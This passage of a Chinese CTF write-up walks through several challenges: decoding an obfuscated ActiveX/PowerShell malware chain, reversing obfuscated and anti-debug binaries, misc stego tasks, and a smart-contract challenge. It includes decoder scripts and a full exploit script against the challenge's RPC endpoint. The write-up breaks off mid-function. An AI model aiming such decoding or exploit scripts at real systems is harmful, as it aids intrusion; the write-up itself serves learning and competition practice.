    702, 651, 658, 698, 698, 701, 698, 649, 699, 658, 698, 658, 702, 651, 657, 651, 698,
    701, 698, 650, 698, 658, 702, 650, 698, 703, 698, 649, 698, 654, 698, 656, 698, 658,
    702, 699, 702, 655, 699, 699, 698, 651, 702, 655, 698, 657, 702, 655, 698, 699, 702,
    699, 699, 650, 702, 654, 702, 651, 657, 651, 698, 701, 698, 650, 698, 658, 702, 654,
    703, 656, 702, 698, 702, 653, 658, 656, 658, 703, 698, 703, 699, 702, 698, 654, 699,
    700, 699, 657, 657, 702, 698, 649, 698, 652, 698, 703, 698, 656, 658, 650, 703, 655,
    703, 655, 657, 703, 699, 702, 698, 658, 698, 701, 699, 657, 698, 658, 702, 653, 702,
    653, 657, 699, 698, 658, 699, 657, 702, 650, 658, 698, 698, 701, 699, 702, 698, 654,
    698, 701, 698, 702, 698, 649, 698, 658, 702, 700, 698, 703, 703, 657, 657, 653, 702,
    700, 702, 650, 658, 698, 698, 701, 698, 649, 699, 658, 698, 658, 657, 652, 702, 654,
    702, 651, 702, 653, 702, 653, 657, 699, 698, 658, 699, 657, 702, 650, 658, 698, 698,
    701, 699, 702, 698, 654, 698, 701, 698, 702, 698, 649, 698, 658, 702, 700, 657, 701,
    702, 654, 702, 651, 658, 698, 698, 701, 698, 649, 699, 658, 698, 658, 702, 654, 702,
    651, 657, 654, 698, 651, 699, 698, 698, 652, 698, 656, 698, 658, 702, 653, 702, 653,
    658, 698, 698, 701, 699, 702, 698, 654, 698, 701, 698, 702, 698, 649, 698, 658, 702,
    700, 703, 703, 702, 700, 702, 650, 658, 698, 698, 701, 698, 649, 702, 654, 702, 654,
    702, 654, 702, 654, 702, 702, 703, 656, 640, 645, 640, 647, 724, 651, 726, 640, 642,
    633, 725, 633, 638, 633, 724, 633, 692, 700, 705, 698, 715, 694, 641, 692, 668, 712,
    711, 719, 702, 715, 717, 694, 659, 659, 685, 712, 667, 722, 717, 702, 641, 637, 696,
    647, 687, 698, 709, 718, 702, 645, 650, 655, 642, 633, 646, 699, 721, 712, 715, 633,
    640, 651, 649, 653, 640, 642, 633, 726, 642, 633, 646, 707, 712, 706, 711, 633, 640,
    640, 660, 639, 633, 637, 670, 671, 685, 670, 647, 684, 718, 699, 716, 717, 715, 706,
    711, 704, 641, 649, 645, 652, 642, 633, 637, 670, 671, 685, 670, 647, 684, 718, 699,
    716, 717, 715, 706, 711, 704, 641, 652, 642
]

# --- 执行解码并打印结果 ---

decoded_object_name = decode_string_from_numbers(array_for_object)
decoded_payload_command = decode_string_from_numbers(array_for_payload)

print("--- 解码结果 ---")
print("\n[+] 解码后的ActiveX对象名称:")
print(decoded_object_name)

print("\n[!] 解码后的恶意Payload (PowerShell命令):")
print(decoded_payload_command)
print("\n--- 分析结束 ---")
```

又得到一串powershell代码，里面有串加密的hex值，再给ai去处理一下

![01e93253-6320-4644-a656-f1cfdc8e3ffd](./images/09.webp)

解出来有个图片，访问一下下载下来，010看看

![10c6d647-5e4e-4452-afed-c26c46ee5243](./images/10.webp)

发现是被处理过的powershell代码

![81ac7a90-2e95-4ee4-9808-887617c82653](D:%5c%e6%97%a5%e5%b8%b8%e5%b7%a5%e5%85%b7%5c%e5%be%ae%e4%bf%a1%5c%e6%96%87%e4%bb%b6%5cxwechat_files%5cwxid_ignfdi0n40bt22_e01f%5ctemp%5cInputTemp%5c81ac7a90-2e95-4ee4-9808-887617c82653.png)

丢给gemini让他写个分析的脚本

```python
import re

def parse_obfuscated_ps1(file_path):
    """
    解析经过混淆的 PowerShell 脚本文件，并提取其隐藏的真实代码。

    参数:
    file_path (str): s.ps1 文件的路径。

    返回:
    str: 解码后的 PowerShell 脚本内容，如果解析失败则返回错误信息。
    """
    try:
        with open(file_path, 'r', encoding='utf-8') as f:
            content = f.read()
    except Exception as e:
        return f"错误：无法读取文件 {file_path}。原因: {e}"

    # 1. 根据脚本逻辑，定义从变量名到对应数字（字符串形式）的映射
    # 这些值是通过分析 s.ps1 文件第一部分的变量赋值得到的
    # $u=0, $b=1, $q=2, $z=3, $o=4, $d=5, $h=6, $e=7, $i=8, $l=9, $x=6
    var_map = {
        'u': '0', 'b': '1', 'q': '2', 'z': '3', 'o': '4',
        'd': '5', 'h': '6', 'e': '7', 'i': '8', 'x': '6', 'l': '9'
    }

    # 2. 从完整脚本中定位并提取核心载荷部分
    # 载荷是以 "$g" 开头，由 "+" 连接的大量字符串
    match = re.search(r'\(\$g(.+)\)', content, re.DOTALL)
    if not match:
        return "错误：未能在文件中找到预期的混淆载荷格式。"

    payload = match.group(1)

    # 3. 移除加号，并按 "$g" 分割成代表各个字符编码的块
    payload = payload.replace('+', '')
    char_code_chunks = payload.split('$g')

    # 4. 解码每个块
    decoded_script = ""
    # 第一个块是空的，从第二个开始遍历
    for chunk in char_code_chunks:
        if not chunk:
            continue

        num_str = ""
        # 将块中的每个字符变量替换为其对应的数字
        for char_var in chunk:
            num_str += var_map.get(char_var, '')

        if num_str:
            try:
                # 将数字字符串转换为整数，再通过 chr() 转换为对应的 ASCII 字符
                char_code = int(num_str)
                decoded_script += chr(char_code)
            except (ValueError, OverflowError):
                # 如果转换失败，则忽略这个块
                pass

    return decoded_script

# --- 使用示例 ---
# 请将 's.ps1' 替换为您文件的实际路径
file_to_parse = 's.ps1'
deobfuscated_code = parse_obfuscated_ps1(file_to_parse)

print("--- 解码后的 PowerShell 脚本 ---")
print(deobfuscated_code)
```

解出来就有了

![4d2342a4-cc78-4e0f-9b02-864e1bbf7333](./images/11.webp)

### obfusheader.h

#### 知识点省流

动调跟踪数据流

#### WP

先去花

然后开始分析，搜索字符串找到输入的地方

![daa967b0-4b57-4ada-ac15-68cf2ad841c3](./images/12.webp)

定位到函数中，打上硬件断点，开始调试

![9e4b2a15-5bfd-4fc3-81e0-bfec14401c64](./images/13.webp)

简单测试一下可以知道输入长度是40，0x28

![3cfa4577-3b7b-41f4-bef3-b96a44e20c8e](./images/14.webp)

![3b35e68f-8ede-4179-9e93-0d4dd30faff4](./images/15.webp)

往下走，这里计算了字符串长度

![b9088388-2453-4097-8223-ef3664c59ec4](./images/16.webp)

接着往下走，这里函数进行了异或

![8cc0ca11-ccc1-4699-ab37-d8b999184bd3](./images/17.webp)

接着往下走，提取密文

![62c18f4a-63d9-49d4-ae90-b4c88ef71fa6](./images/18.webp)

然后拿厨子跟我们输入的a解异或得到异或的key

![5442f61d-96af-468e-9a1d-93f42a4dcdd2](./images/19.webp)

接着调试，往下走，这里函数执行了一波高低位互换取反

![a3820d16-eda8-45f2-b4f2-06b405a97dec](./images/20.webp)

接着走，直到程序输出加密完成，这里就是我们要的密文

![37fc6758-478c-461f-bf9c-25c311888155](./images/21.webp)

提出密文，搓脚本还原，将前面的高低位互换取反逆向回去就好

```python
enc = [0x5C,0xAF,0xB0,0x1C,0xFC,0xEF,0xC7,0x8D,0x03,0xCF,0x00,0x39,0x41,0xBE,0x47,0x2D,0x1C,0x48,0xFD,0xFA,0x7F,0x0F,0xD0,0xFA,0xFA,0x68,0x83,0xFD,0x73,0xA8,0x06,0x1E,0xCC,0x7B,0x42,0xAC,0x67,0xBB,0xDD,0x1B]

def decode_byte(b):
    b = ~b & 0xFF                      # 取反并确保保持8位
    return ((b >> 4) | (b << 4)) & 0xFF  # 高低4位交换

result = [decode_byte(b) for b in enc]
print(result)
```

最后在厨子那再处理一下，然后用前面的key去异或即可得到flag

![36980f7f-3795-42ae-be3f-eeb9cde69f3f](./images/22.webp)

### Qt_Creator

#### 知识点省流

qt程序逆向

#### WP

简单的qt逆向

装好之后拿ida分析，发现调试就退出 应该是有反调试

字符串搜索找到debugger，定位到exit的部分，将他force jump一下就能绕过反调试

![3201694a-2435-400e-9e27-360151ec88c6](./images/23.webp)

进程序里走一下流程，发现注册码错了之后会直接退出程序，所以我们可以直接定位exit的函数调用的位置，去确定注册码判定的函数在哪里
简单找一下就能确定这里是关键函数，其中进行了字符串的比对判断

![41122bcb-41a4-44ae-8cc0-4fb8d5ca8111](./images/24.webp)

在v23处打断点后动调，输入内容并确认后，跳转到v23对应的地址，然后数据类型转换

![](./images/25.webp)

双击进入即可看到下面的flag

![7be93ccc-b200-409f-b2ed-abec17a974c8](./images/26.webp)

## Misc

### v我50(R)MB

#### 知识点省流

奇妙的用户侧数据泄露（？）

#### WP

根据题目的意思就是留了张原图没删干净，可以在用户侧获取，那么考虑的就是前端url、network是否有多余的请求、有没有本地缓存什么的

看了看都不行

遂抓包，抓那个图片的链接

一抓发现抓到的就是完整的图，导出来就行（很神奇不知道什么原理）

### 提前放出附件

#### 知识点省流

压缩包明文攻击-tar变种

#### WP

给了个store存储的加密zip

明文攻击，里面是个tar，010分析一下发现有很多0，直接拿0来做明文，秒了

![f5babd42-5a7b-4c14-9fd0-152a3168fe06](./images/27.webp)

### PNG Master

#### 知识点省流

png考点小串烧

#### WP

给了png

lsb藏了一段flag

010图片末尾藏了一段flag

最后的idat块提取出来zlib解压得到一个压缩包，里面两个文档

其中一个里面有零宽字节，解出来提示是文件名xor

拿secret跟里面的内容异或得到第三段flag

## Blockchain

### 生蚝的宝藏

#### 知识点省流

有点小套的区块链源码反汇编解密

#### WP

没有给代码，只有靶机，连接后选项1创建账号，2生成合约

梭个脚本去读取合约中的字节码

```python
import requests
import json

RPC_URL = "http://106.15.138.99:8545/"
TX_HASH = "0xc73e1c61aecf5846967e7b5c5b247368ee8e10f6e983909ed49c8c595d46678f"
CONTRACT_ADDR = "0xb060167a0935147ec47d42c063D598F9D1bdd930"
TOKEN = "v4.local.bNTzLDPFWah18XcBPIxDtYcu28miMffUqUrVOLqJLbcm8fI_K_fUIGHArL-GDxoOK7UryKCbrBtV0AC5gW1RfEdvJLhSoPfKBEA9s7mQyzf7TLRoEC0hGsb4b9aI4zijrGjP1x27o4c-7oceSmbWtGUWj1oZtKkIjpupz49RZ0OjOw.T3lzdGVyVHJlYXN1cmU"

headers = {"Authorization": f"Bearer {TOKEN}"}

# Slot 0
payload_storage = {
    "jsonrpc": "2.0",
    "method": "eth_getStorageAt",
    "params": [CONTRACT_ADDR, "0x0", "latest"],
    "id": 1
}
slot_0 = requests.post(RPC_URL, json=payload_storage).json().get('result')
print("Slot 0:", slot_0)

def get_tx():
    payload = {
        "jsonrpc": "2.0",
        "method": "eth_getTransactionByHash",
        "params": [TX_HASH],
        "id": 1
    }
    try:
        print("尝试请求交易信息...")
        resp = requests.post(RPC_URL, json=payload, headers=headers, timeout=10).json()
        data = resp.get('result')
        if data is None:
            print("无返回内容:", json.dumps(resp, indent=2))
        else:
            # 打印 json 格式内容
            print(json.dumps(data, indent=2) if not isinstance(data, str) else data)
        return data
    except Exception as e:
        print("请求失败:", e)

tx_content = get_tx()
```

得到一串input数据，看开头6080确定是合约字节码，同时丢给厨子解一下

![image-20250818023412652](./images/28.webp)

得到半个flag说是（同时这串flag的hex值正好是46位，这是伏笔）

![image-20250818023504167](./images/29.webp)

反汇编一下合约字节码 <https://app.dedaub.com/decompile>

上面input的内容给的是字节码，用反编译网站反编译一下得到了伪代码

```javascript
// Decompiled by library.dedaub.com
// 2025.08.15 13:23 UTC
// Compiled using the solidity compiler version 0.8.9

// Data structures and variables inferred from the use of storage instructions
uint256[] ___function_selector__; // STORAGE[0x0]
bool stor_1_0_0; // STORAGE[0x1] bytes 0 to 0

// Note: The function selector is not present in the original solidity code.
// However, we display it for the sake of completeness.

function __function_selector__() public payable {
    MEM[64] = 128;
    require(!msg.value);
    MEM[MEM[64]:MEM[64] + this.code.size - 2032] = this.code[2032:2032 + this.code.size - 2032];
    MEM[64] = MEM[64] + (this.code.size - 2032);
    require(MEM[64] + (this.code.size - 2032) - MEM[64] >= 32);
    require(MEM[MEM[64]] <= uint64.max);
    require(MEM[64] + MEM[MEM[64]] + 31 < MEM[64] + (this.code.size - 2032));
    v0 = MEM[MEM[64] + MEM[MEM[64]]];
    require(v0 <= uint64.max, Panic(65)); // failed memory allocation (too much memory)
    require(!((MEM[64] + (63 + (0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffe0 & v0 + 31) & 0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffe0) < MEM[64]) | (MEM[64] + (63 + (0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffe0 & v0 + 31) & 0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffe0) > uint64.max)), Panic(65)); // failed memory allocation (too much memory)
    MEM[64] = MEM[64] + (63 + (0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffe0 & v0 + 31) & 0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffe0);
    require(MEM[64] + MEM[MEM[64]] + v0 + 32 <= MEM[64] + (this.code.size - 2032));
    v1 = v2 = 0;
    while (v1 < v0) {
        MEM[32 + (v1 + MEM[64])] = MEM[32 + (v1 + (MEM[64] + MEM[MEM[64]]))];
        v1 += 32;
    }
    if (v1 > v0) {
        MEM[MEM[64] + v0 + 32] = 0;
    }
    require(v0 <= uint64.max, Panic(65)); // failed memory allocation (too much memory)
    v3 = new bytes[](v0);
    if (v0) {
        CALLDATACOPY(v3.data, msg.data.length, v0);
    }
    v4 = v5 = 0;
    while (v4 < v0) {
        require(v6.length, Panic(18)); // division by zero
        require(v4 % v6.length < v6.length, Panic(50)); // access an out-of-bounds or negative index of bytesN array or slice
        require(v4 < v0, Panic(50)); // access an out-of-bounds or negative index of bytesN array or slice
        require(v4 < v3.length, Panic(50)); // access an out-of-bounds or negative index of bytesN array or slice
        MEM8[32 + v4 + v3] = (byte(bytes1((MEM[32 + v4 + MEM[64]] >> 248 << 248 >> 248 ^ v6[v4 % v6.length] >> 248 << 248 >> 248) << 248), 0x0)) & 0xFF;
        require(v4 != uint256.max, Panic(17)); // arithmetic overflow or underflow
        v4 += 1;
    }
    v7 = v8 = v3.data;
    v9 = v10 = ___function_selector__.length >> 1;
    if (!(___function_selector__.length & 0x1)) {
        v9 = v11 = v10 & 0x7f;
    }
    require(___function_selector__.length & 0x1 != v9 < 32, Panic(34)); // access to incorrectly encoded storage byte array
    v12 = v13 = ___function_selector__.data;
    if (v3.length) {
        if (31 < v3.length) {
            ___function_selector__.length = 1 + (v3.length + v3.length);
            if (v3.length) {
                while (v8 + v3.length > v7) {
                    STORAGE[v12] = MEM[v7];
                    v7 += 32;
                    v12 += 1;
                }
            }
        } else {
            ___function_selector__.length = v3.length + v3.length | bytes31(MEM[v8]);
        }
    } else {
        ___function_selector__.length = 0;
    }
    while (v13 + (31 + v9 >> 5) > v12) {
        STORAGE[v12] = 0;
        v12 += 1;
    }
    stor_1_0_0 = 0;
    MEM[0:1113] = 0x608060405234801561001057600080fd5b50600436106100365760003560e01c80635cc4d8121461003b57806364d98f6e14610050575b600080fd5b61004e61004936600461023a565b61006a565b005b60015460ff16604051901515815260200160405180910390f35b61007381610112565b60405160200161008391906102eb565b6040516020818303038152906040528051906020012060006040516020016100ab9190610326565b60405160208183030381529060405280519060200120146101035760405162461bcd60e51b815260206004820152600e60248201526d57726f6e6720547265617375726560901b604482015260640160405180910390fd5b506001805460ff191681179055565b60408051808201909152600c81526b35b2bcaf9b9b9a1c1b331ab360a11b60208201528151606091839160009067ffffffffffffffff81111561015757610157610224565b6040519080825280601f01601f191660200182016040528015610181576020820181803683370190505b50905060005b835181101561021b578283518261019e91906103c2565b815181106101ae576101ae6103e4565b602001015160f81c60f81b60f81c8482815181106101ce576101ce6103e4565b602001015160f81c60f81b60f81c1860f81b8282815181106101f2576101f26103e4565b60200101906001600160f81b031916908160001a90535080610213816103fa565b915050610187565b50949350505050565b634e487b7160e01b600052604160045260246000fd5b60006020828403121561024c57600080fd5b813567ffffffffffffffff8082111561026457600080fd5b818401915084601f83011261027857600080fd5b81358181111561028a5761028a610224565b604051601f8201601f19908116603f011681019083821181831017156102b2576102b2610224565b816040528281528760208487010111156102cb57600080fd5b826020860160208301376000928101602001929092525095945050505050565b6000825160005b8181101561030c57602081860181015185830152016102f2565b8181111561031b576000828501525b509190910192915050565b600080835481600182811c91508083168061034257607f831692505b602080841082141561036257634e487b7160e01b86526022600452602486fd5b8180156103765760018114610387576103b4565b60ff198616895284890196506103b4565b60008a81526020902060005b868110156103ac5781548b820152908501908301610393565b505084890196505b509498975050505050505050565b6000826103df57634e487b7160e01b600052601260045260246000fd5b500690565b634e487b7160e01b600052603260045260246000fd5b600060001982141561041c57634e487b7160e01b600052601160045260246000fd5b506001019056fea26469706673582212200a7575430b832102af3c40db1c12a0d56fa049f68938ec701ae34a9d6e24662b64736f6c63430008090033;
    return MEM[0:1113];
}
```

上面的代码中还有一层字节码，接着反汇编，得到下面最关键的部分

```typescript
// Decompiled by library.dedaub.com
// 2025.08.15 16:53 UTC
// Compiled using the solidity compiler version 0.8.9

// Data structures and variables inferred from the use of storage instructions
uint256[] array_0; // STORAGE[0x0]
bool _isSolved; // STORAGE[0x1] bytes 0 to 0

function fallback() public payable {
    revert();
}

function 0x5cc4d812(bytes varg0) public payable {
    require(msg.data.length - 4 >= 32);
    require(varg0 <= uint64.max);
    require(4 + varg0 + 31 < msg.data.length);
    require(varg0.length <= uint64.max, Panic(65)); // failed memory allocation (too much memory)
    v0 = new bytes[](varg0.length);
    require(!((v0 + (63 + (0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffe0 & varg0.length + 31) & 0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffe0) < v0) | (v0 + (63 + (0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffe0 & varg0.length + 31) & 0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffe0) > uint64.max)), Panic(65)); // failed memory allocation (too much memory)
    require(4 + varg0 + varg0.length + 32 <= msg.data.length);
    CALLDATACOPY(v0.data, varg0.data, varg0.length);
    v0[varg0.length] = 0;
    require(v0.length <= uint64.max, Panic(65)); // failed memory allocation (too much memory)
    v1 = new bytes[](v0.length);
    if (v0.length) {
        CALLDATACOPY(v1.data, msg.data.length, v0.length);
    }
    v2 = v3 = 0;
    while (v2 < v0.length) {
        require(v4.length, Panic(18)); // division by zero
        require(v2 % v4.length < v4.length, Panic(50)); // access an out-of-bounds or negative index of bytesN array or slice
        require(v2 < v0.length, Panic(50)); // access an out-of-bounds or negative index of bytesN array or slice
        require(v2 < v1.length, Panic(50)); // access an out-of-bounds or negative index of bytesN array or slice
        MEM8[32 + v2 + v1] = (byte(bytes1((v0[v2] >> 248 << 248 >> 248 ^ v4[v2 % v4.length] >> 248 << 248 >> 248) << 248), 0x0)) & 0xFF;
        require(v2 != uint256.max, Panic(17)); // arithmetic overflow or underflow
        v2 += 1;
    }
    v5 = new uint256[](v1.length + v5.data - MEM[64] - 32);
    v6 = v7 = 0;
    while (v6 < v1.length) {
        MEM[v6 + v5.data] = v1[v6];
        v6 += 32;
    }
    if (v6 > v1.length) {
        MEM[v5.data + v1.length] = 0;
    }
    MEM[64] = v1.length + v5.data;
    v8 = v5.length;
    v9 = v5.data;
    v10 = new uint256[](v11 - MEM[64] - 32);
    v11 = v12 = 0;
    v13 = v14 = array_0.length >> 1;
    if (!(array_0.length & 0x1)) {
        v13 = v15 = v14 & 0x7f;
    }
    require(array_0.length & 0x1 != v13 < 32, Panic(34)); // access to incorrectly encoded storage byte array
    if (!(array_0.length & 0x1)) {
        MEM[v10.data] = bytes31(array_0.length);
        v11 = v16 = v10.data + v13;
    } else if (array_0.length & 0x1 == 1) {
        v17 = v18 = array_0.data;
        v19 = v20 = 0;
        while (v19 < v13) {
            MEM[v19 + v10.data] = STORAGE[v17];
            v17 += 1;
            v19 += 32;
        }
        v11 = v21 = v10.data + v13;
    }
    v22 = v10.length;
    v23 = v10.data;
    require(keccak256(v10) == keccak256(v5), Error('Wrong Treasure'));
    _isSolved = 1;
}

function isSolved() public payable {
    return _isSolved;
}

// Note: The function selector is not present in the original solidity code.
// However, we display it for the sake of completeness.

function __function_selector__( function_selector) public payable {
    MEM[64] = 128;
    require(!msg.value);
    if (msg.data.length >= 4) {
        if (0x5cc4d812 == function_selector >> 224) {
            0x5cc4d812();
        } else if (0x64d98f6e == function_selector >> 224) {
            isSolved();
        }
    }
    fallback();
}
```

经过摸索，大概确定下来就是，我们需要传入一个数据，他跟代码中的某个key异或后，要等于合约中array_0的值，这样issolved就可以变为1了

问题在于key是什么，array_0是可以写脚本输出的，得到了key就可以将需要传入的数据给逆推出来

经过各种尝试和ai拷打都没有结果

后面我注意到两点

一个是array_0的长度是46字节，而前面提到的这个字节码中的hex值也是46字节（对这串hex再转成hex）

![ee8c4180-94db-4553-ab00-c8a177d950b3](./images/30.webp)

太巧了这个，所以我根据伪代码中的异或逻辑，将这两个值异或了，结果没想到居然出了明文

![43c6223b-010c-452e-8dc3-cfc4b459f8a4](./images/31.webp)

这时候我以为这半串flag的hex的hex值就是key了，结果试了下还是不行

过了会又想到可能真正的key是’key_77486f5f'

试了一下就出了，又被套娃到了

exp如下，需要手动去水龙头那给一下eth，gemini和claude都给出了能提交的脚本，下面这版是claude的

```python
#!/usre/bin/env python3
import socket
import re
import time
import requests
from web3 import Web3
from eth_account import Account
from Crypto.Hash import keccak
import json

# Configuration
RPC_URL = "http://106.15.138.99:8545/"
FAUCET_URL = "http://106.15.138.99:8080/"
NC_HOST = "challenge.xinshi.fun"
NC_PORT = 44088

def connect_nc(host, port):
    """Connect to NC server"""
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((host, port))
    return s

def send_and_receive(sock, message, timeout=2):
    """Send message and receive response"""
    sock.send((message + '\n').encode())
    time.sleep(timeout)
    data = b''
    sock.settimeout(0.5)
    while True:
        try:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk
        except socket.timeout:
            break
    return data.decode('utf-8', errors='ignore')

def create_account():
    """Step 1: Create account and get token"""
    print("[*] Creating account...")
    sock = connect_nc(NC_HOST, NC_PORT)

    # Receive initial message
    initial = send_and_receive(sock, "", timeout=1)
    print(initial)

    # Send choice 1
    response = send_and_receive(sock, "1")
    print(response)

    # Parse deployer account and token
    deployer_match = re.search(r'deployer account: (0x[a-fA-F0-9]{40})', response)
    token_match = re.search(r'token: ([^\s]+)', response)

    if not deployer_match or not token_match:
        raise Exception("Failed to parse account info")

    deployer_address = deployer_match.group(1)
    token = token_match.group(1)

    sock.close()

    print(f"[+] Deployer Address: {deployer_address}")
    print(f"[+] Token: {token}")

    return deployer_address, token

def get_faucet(address, token):
    """Get test ETH from faucet"""
    print(f"[*] Getting ETH from faucet for {address}...")

    headers = {
        'Authorization': f'Bearer {token}',
        'Content-Type': 'application/json'
    }

    data = {
        'address': address
    }

    try:
        response = requests.post(FAUCET_URL, headers=headers, json=data)
        print(f"[+] Faucet response: {response.status_code}")
        if response.status_code == 200:
            print("[+] Successfully got ETH from faucet")
        else:
            print(f"[!] Faucet request may have failed: {response.text}")
    except Exception as e:
        print(f"[!] Faucet error: {e}")

    # Wait for transaction to be mined
    time.sleep(5)

def wait_for_eth(address, min_balance=0.001, timeout=200):
    """Wait for ETH to arrive in account"""
    print(f"[*] Waiting for ETH in account {address}...")
    print(f"[*] Minimum balance required: {min_balance} ETH")
    print(f"[*] Timeout: {timeout} seconds")

    w3 = Web3(Web3.HTTPProvider(RPC_URL))
    start_time = time.time()

    while time.time() - start_time < timeout:
        try:
            balance = w3.eth.get_balance(address)
            balance_eth = w3.from_wei(balance, 'ether')

            if balance_eth >= min_balance:
                print(f"[+] Balance found: {balance_eth} ETH")
                return True
            else:
                elapsed = int(time.time() - start_time)
                print(f"[*] Checking... Current balance: {balance_eth} ETH | Time elapsed: {elapsed}s", end='\r')
                time.sleep(2)
        except Exception as e:
            print(f"[!] Error checking balance: {e}")
            time.sleep(2)

    print(f"\n[!] Timeout: No sufficient ETH received after {timeout} seconds")
    return False

def deploy_contract(token):
    """Step 2: Deploy contract"""
    print("[*] Deploying contract...")
    sock = connect_nc(NC_HOST, NC_PORT)

    # Receive initial message
    initial = send_and_receive(sock, "", timeout=1)

    # Send choice 2
    response = send_and_receive(sock, "2")

    # Send token
    response = send_and_receive(sock, token, timeout=5)
    print(response)

    # Parse contract address
    contract_match = re.search(r'contract address: (0x[a-fA-F0-9]{40})', response)
    tx_match = re.search(r'transaction hash: (0x[a-fA-F0-9]{64})', response)

    if not contract_match:
        # Check for error message
        if "send test ether" in response.lower():
            print("[!] Insufficient ETH for deployment")
        raise Exception("Failed to parse contract address")

    contract_address = contract_match.group(1)
    tx_hash = tx_match.group(1) if tx_match else None

    sock.close()

    print(f"[+] Contract Address: {contract_address}")
    print(f"[+] Transaction Hash: {tx_hash}")

    return contract_address, tx_hash

def solve_challenge(contract_address, deployer_address, token):
    """Solve the CTF challenge"""
    print(f"[*] Solving challenge for contract {contract_address}...")

    # Connect to Web3
    w3 = Web3(Web3.HTTPProvider(RPC_URL))

    # Create a new account for solving (since we don't have the deployer's private key)
    solver_account = Account.create()
    solver_address = solver_account.address
    solver_private_key = solver_account.key.hex()

    print(f"[+] Solver Address: {solver_address}")
    print(f"[+] Solver Private Key: {solver_private_key}")

    # Get ETH for solver account from faucet
    print("[*] Getting ETH for solver account...")
    get_faucet(solver_address, token)

    # Wait for ETH to arrive
    if not wait_for_eth(solver_address, min_balance=0.001, timeout=160):
        print("[!] Failed to get ETH for solver account")
        return False

    # Get the storage value at slot 0 (array_0)
    print("[*] Reading contract storage...")

    # Read storage slot 0 to get array length and data
    slot0 = w3.eth.get_storage_at(contract_address, 0)
    print(f"[+] Storage slot 0: {slot0.hex()}")

    # Parse the array data based on Solidity storage layout
    array_length_raw = int.from_bytes(slot0, 'big')

    if array_length_raw & 1 == 0:
        # Short array (length < 32), data is in slot 0
        array_length = (array_length_raw) >> 1  # Remove the encoding
        print(f"[+] Short array, length: {array_length}")

        # For short arrays, the length is encoded in the last byte
        # and the data fills the rest of the slot from the beginning
        actual_length = slot0[-1] >> 1  # Last byte contains length*2
        array_data = slot0[:actual_length]
        print(f"[+] Actual array length from last byte: {actual_length}")
        print(f"[+] Array data: {array_data.hex()}")
    else:
        # Long array (length >= 32)
        array_length = (array_length_raw - 1) // 2
        print(f"[+] Long array, length: {array_length}")

        # Calculate storage slot for array data
        slot_hash = Web3.keccak(b'\x00' * 32)

        # Read array data from storage
        array_data = b''
        num_slots = (array_length + 31) // 32

        for i in range(num_slots):
            slot_index = int.from_bytes(slot_hash, 'big') + i
            slot_data = w3.eth.get_storage_at(contract_address, slot_index)
            array_data += slot_data

        array_data = array_data[:array_length]
        print(f"[+] Array data: {array_data.hex()}")

    # The XOR key from the decompiled code
    # Looking at the decompiled code: shl(0xa1, 0x35b2bcaf9b9b9a1c1b331ab3)
    # This is a 13-byte key
    xor_key = bytes.fromhex('6b65795f3737343836663566') #key_77486f5f的hex值

    print(f"[+] XOR key: {xor_key.hex()}")
    print(f"[+] Stored array (plaintext): {array_data.hex()}")

    # The contract expects us to send the encrypted data
    # So we need to XOR the stored plaintext with the key to get the encrypted version
    encrypted_treasure = bytearray()
    for i in range(len(array_data)):
        encrypted_treasure.append(array_data[i] ^ xor_key[i % len(xor_key)])

    print(f"[+] Encrypted treasure to send: {bytes(encrypted_treasure).hex()}")

    # Prepare the function call
    # Function selector for 0x5cc4d812
    function_selector = '5cc4d812'  # Remove 0x prefix

    # ABI encode the bytes parameter
    # Format: selector + offset(32 bytes) + length(32 bytes) + data(padded to 32 bytes)
    offset = (32).to_bytes(32, 'big')  # Offset to dynamic data
    length = len(encrypted_treasure).to_bytes(32, 'big')  # Length of bytes

    # Pad data to multiple of 32 bytes
    padded_data = bytes(encrypted_treasure)
    if len(padded_data) % 32 != 0:
        padded_data += b'\x00' * (32 - len(padded_data) % 32)

    # Construct call data
    call_data = bytes.fromhex(function_selector) + offset + length + padded_data

    print(f"[+] Call data: {call_data.hex()}")

    # Build transaction
    try:
        nonce = w3.eth.get_transaction_count(solver_address)
        gas_price = w3.eth.gas_price

        transaction = {
            'to': contract_address,
            'from': solver_address,
            'data': call_data,
            'gas': 500000,
            'gasPrice': gas_price,
            'nonce': nonce,
            'chainId': w3.eth.chain_id
        }

        # Sign and send transaction
        signed_tx = w3.eth.account.sign_transaction(transaction, solver_private_key)

        # Use the correct attribute name for different versions of eth-account
        try:
            raw_tx = signed_tx.rawTransaction
        except AttributeError:
            raw_tx = signed_tx.raw_transaction

        tx_hash = w3.eth.send_raw_transaction(raw_tx)

        print(f"[+] Transaction sent: {tx_hash.hex()}")

        # Wait for transaction receipt
        print("[*] Waiting for transaction to be mined...")
        receipt = w3.eth.wait_for_transaction_receipt(tx_hash, timeout=120)

        if receipt.status == 1:
            print("[+] Transaction successful!")
            print(f"[+] Gas used: {receipt.gasUsed}")

            # Check if isSolved() returns true
            # Function selector for isSolved(): 0x64d98f6e
            result = w3.eth.call({
                'to': contract_address,
                'data': '0x64d98f6e'
            })

            is_solved = int.from_bytes(result, 'big') == 1
            print(f"[+] isSolved() = {is_solved}")

            return is_solved
        else:
            print(f"[!] Transaction failed! Status: {receipt.status}")
            print(f"[!] Gas used: {receipt.gasUsed}")

            # Try to get revert reason
            try:
                w3.eth.call(transaction, receipt.blockNumber)
            except Exception as revert_error:
                print(f"[!] Revert reason: {revert_error}")

            return False

    except Exception as e:
        print(f"[!] Transaction error: {e}")
        import traceback
        traceback.print_exc()
        return False

def get_flag(token):
    """Step 3: Get flag"""
    print("[*] Getting flag...")
    sock = connect_nc(NC_HOST, NC_PORT)

    # Receive initial message
    initial = send_and_receive(sock, "", timeout=1)

    # Send choice 3
    response = send_and_receive(sock, "3")

    # Send token
    response = send_and_receive(sock, token, timeout=3)
    print(response)

    sock.close()

    # Parse flag
    flag_match = re.search(r'(flag\{[^}]+\})', response, re.IGNORECASE)
    if flag_match:
